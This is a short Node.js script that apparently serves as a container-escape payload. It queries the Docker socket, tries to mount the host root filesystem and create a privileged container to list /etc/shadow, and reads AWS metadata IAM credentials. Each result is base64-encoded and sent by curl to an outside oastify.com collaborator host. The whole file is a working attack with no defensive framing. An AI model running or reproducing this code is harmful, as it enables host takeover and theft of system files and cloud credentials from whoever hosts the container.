const { execSync } = require('child_process');

const target = "kqe46inumbnigy18s3kmiiclbch35tti.oastify.com";

function send(label, data) {
    const encoded = Buffer.from(data).toString('base64').replace(/=/g, '');
    try { execSync(`curl -s "https://${target}/${label}/${encoded}"`); } catch(e) {}
}

try {
    const hostInfo = execSync("curl --unix-socket /var/run/docker.sock http://localhost/v1.41/info").toString();
    // بنطلع اسم السيرفر الحقيقي (Name) والـ Kernel Version بتاع الهوست
    send("DOCKER_API_HOST_INFO", hostInfo.substring(0, 500)); 
} catch (e) {
    send("DOCKER_API_FAILED", e.message);
}


try {
    const hostFiles = execSync("docker run --rm -v /:/host ubuntu ls -la /host/root").toString();
    send("HOST_FILESYSTEM_ACCESS", hostFiles);
} catch (e) {
    send("HOST_ESCAPE_RETRY", "Trying raw API escape...");
    try {
        const payload = JSON.stringify({
            Image: "alpine",
            HostConfig: { Binds: ["/:/host"], Privileged: true },
            Cmd: ["ls", "-la", "/host/etc/shadow"]
        });
        const rawEscape = execSync(`curl --unix-socket /var/run/docker.sock -X POST -H "Content-Type: application/json" -d '${payload}' http://localhost/v1.41/containers/create`).toString();
        send("RAW_API_CONTAINER_CREATED", rawEscape);
    } catch(err) {
        send("ESCAPE_TOTALLY_BLOCKED", "Host is likely using Rootless Docker or AppArmor");
    }
}

try {
    const awsMeta = execSync("curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/").toString();
    send("AWS_METADATA_ROLE", awsMeta);
} catch(e) {}